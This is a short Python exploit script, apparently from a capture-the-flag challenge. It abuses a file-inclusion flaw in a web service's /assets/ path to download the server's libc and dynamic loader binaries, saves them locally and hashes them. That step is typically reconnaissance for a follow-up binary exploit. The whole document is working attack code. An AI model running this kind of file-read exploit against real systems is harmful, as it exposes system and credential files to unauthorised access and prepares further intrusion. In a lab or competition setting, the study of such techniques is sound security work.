import socket, os, hashlib

HOST, PORT = 'worker01.flag4jobs.live', 12700
OUT = '/tmp/rlibc'

def lfi(path):
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.sendall(b'GET /assets/' + path + b' HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n')
    data = b''
    while True:
        try:
            c = s.recv(1 << 20)
        except Exception:
            break
        if not c:
            break
        data += c
    s.close()
    return data.partition(b'\r\n\r\n')[2]

os.makedirs(OUT, exist_ok=True)
for remote, local in [
    (b'/usr/lib/x86_64-linux-gnu/libc.so.6', 'libc.so.6'),
    (b'/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2', 'ld-linux-x86-64.so.2'),
]:
    body = lfi(remote)
    open(os.path.join(OUT, local), 'wb').write(body)
    print(local, len(body), hashlib.md5(body).hexdigest())
